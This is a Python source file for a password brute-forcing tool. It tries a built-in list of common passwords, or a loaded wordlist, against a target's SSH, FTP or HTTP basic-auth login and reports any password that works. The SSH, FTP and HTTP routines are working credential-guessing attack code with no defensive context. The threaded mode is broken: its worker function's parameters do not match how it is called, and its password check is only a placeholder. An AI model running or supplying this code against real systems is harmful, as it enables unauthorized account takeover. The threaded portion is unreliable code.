import paramiko
import socket
import threading
import time
from queue import Queue

class BruteForce:
    def __init__(self):
        self.queue = Queue()
        self.results = []
        self.found = False
        self.lock = threading.Lock()
    
    def attack(self, target, service, username, wordlist=None):
        """Perform brute force attack on a service"""
        try:
            results = {
                'target': target,
                'service': service,
                'username': username,
                'status': 'failed',
                'password': None,
                'attempts': 0,
                'timestamp': time.time()
            }
            
            # Default wordlist if none provided
            if wordlist is None:
                passwords = self._get_default_wordlist()
            else:
                passwords = self._load_wordlist(wordlist)
            
            if service.lower() == 'ssh':
                results.update(self._ssh_brute_force(target, username, passwords))
            elif service.lower() == 'ftp':
                results.update(self._ftp_brute_force(target, username, passwords))
            elif service.lower() == 'http' or service.lower() == 'https':
                results.update(self._http_brute_force(target, username, passwords))
            else:
                results['error'] = f'Service {service} not supported'
            
            return results
            
        except Exception as e:
            return {'error': str(e)}
    
    def _get_default_wordlist(self):
        """Get default password list"""
        return [
            'password', '123456', '12345678', 'qwerty', 'abc123',
            'monkey', 'master', 'dragon', '111111', 'baseball',
            'iloveyou', 'trustno1', 'sunshine', 'princess', 'admin',
            'welcome', 'shadow', 'ashley', 'football', 'jesus',
            'michael', 'ninja', 'mustang', 'password1', '123456789'
        ]
    
    def _load_wordlist(self, wordlist_path):
        """Load passwords from wordlist file"""
        try:
            with open(wordlist_path, 'r') as f:
                return [line.strip() for line in f if line.strip()]
        except:
            return self._get_default_wordlist()
    
    def _ssh_brute_force(self, target, username, passwords):
        """Brute force SSH"""
        results = {
            'service': 'ssh',
            'attempts': 0,
            'status': 'failed',
            'password': None
        }
        
        for password in passwords:
            results['attempts'] += 1
            try:
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                ssh.connect(target, username=username, password=password, timeout=3)
                ssh.close()
                results['status'] = 'success'
                results['password'] = password
                return results
            except paramiko.AuthenticationException:
                continue
            except Exception as e:
                results['error'] = str(e)
                return results
        
        return results
    
    def _ftp_brute_force(self, target, username, passwords):
        """Brute force FTP"""
        results = {
            'service': 'ftp',
            'attempts': 0,
            'status': 'failed',
            'password': None
        }
        
        for password in passwords:
            results['attempts'] += 1
            try:
                import ftplib
                ftp = ftplib.FTP(target)
                ftp.login(username, password)
                ftp.quit()
                results['status'] = 'success'
                results['password'] = password
                return results
            except ftplib.error_perm:
                continue
            except Exception as e:
                results['error'] = str(e)
                return results
        
        return results
    
    def _http_brute_force(self, target, username, passwords):
        """Brute force HTTP basic auth"""
        results = {
            'service': 'http',
            'attempts': 0,
            'status': 'failed',
            'password': None
        }
        
        for password in passwords:
            results['attempts'] += 1
            try:
                import requests
                response = requests.get(target, auth=(username, password), timeout=3)
                if response.status_code == 200:
                    results['status'] = 'success'
                    results['password'] = password
                    return results
            except Exception as e:
                results['error'] = str(e)
                return results
        
        return results
    
    def threaded_attack(self, target, service, username, wordlist=None, threads=10):
        """Perform threaded brute force attack"""
        results = {
            'target': target,
            'service': service,
            'username': username,
            'status': 'failed',
            'password': None,
            'attempts': 0,
            'threads': threads,
            'timestamp': time.time()
        }
        
        if wordlist is None:
            passwords = self._get_default_wordlist()
        else:
            passwords = self._load_wordlist(wordlist)
        
        # Add passwords to queue
        for password in passwords:
            self.queue.put(password)
        
        # Create threads
        thread_list = []
        for _ in range(threads):
            t = threading.Thread(target=self._worker, args=(target, service, username))
            t.start()
            thread_list.append(t)
        
        # Wait for threads to complete
        for t in thread_list:
            t.join()
        
        results['attempts'] = len(passwords)
        if self.found:
            results['status'] = 'success'
            results['password'] = self.results[0] if self.results else None
        
        return results
    
    def _worker(self, service, username):
        """Worker thread for brute force"""
        while not self.queue.empty() and not self.found:
            password = self.queue.get()
            
            try:
                # Implement service-specific authentication here
                # This is a placeholder - actual implementation depends on service
                time.sleep(0.1)  # Rate limiting
                
                with self.lock:
                    if not self.found:
                        # Simulate check - replace with actual authentication
                        if password == 'correct_password':  # Placeholder
                            self.found = True
                            self.results.append(password)
            
            except Exception:
                pass
            
            self.queue.task_done()
